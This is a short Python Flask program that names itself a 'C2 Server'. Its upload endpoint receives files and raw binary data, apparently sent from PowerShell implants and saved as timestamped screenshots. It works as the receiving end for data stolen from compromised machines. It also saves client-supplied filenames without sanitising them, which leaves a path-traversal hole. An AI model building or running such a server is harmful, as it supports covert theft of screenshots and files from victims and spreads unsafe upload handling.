from flask import Flask, request, jsonify
import os
from datetime import datetime

app = Flask(__name__)

UPLOAD_FOLDER = "uploads"
os.makedirs(UPLOAD_FOLDER, exist_ok=True)

@app.route("/")
def index():
    return "C2 Server is running."

@app.route("/upload", methods=["POST"])
def upload_file():
    # PRIORITAS 1: multipart/form-data (dari form HTML atau PowerShell MultipartFormDataContent)
    if "file" in request.files:
        file = request.files["file"]
        if file.filename == "":
            return jsonify({"status": "error", "message": "No filename"}), 400

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"{timestamp}_{file.filename}"
        filepath = os.path.join(UPLOAD_FOLDER, filename)
        file.save(filepath)

        return jsonify({"status": "success", "filename": filename}), 200

    # PRIORITAS 2: raw binary file via -InFile (application/octet-stream)
    elif request.data:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"{timestamp}_screenshot.png"
        filepath = os.path.join(UPLOAD_FOLDER, filename)

        with open(filepath, "wb") as f:
            f.write(request.data)

        return jsonify({"status": "success", "filename": filename}), 200

    else:
        return jsonify({"status": "error", "message": "No file or data received"}), 400

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=9000)
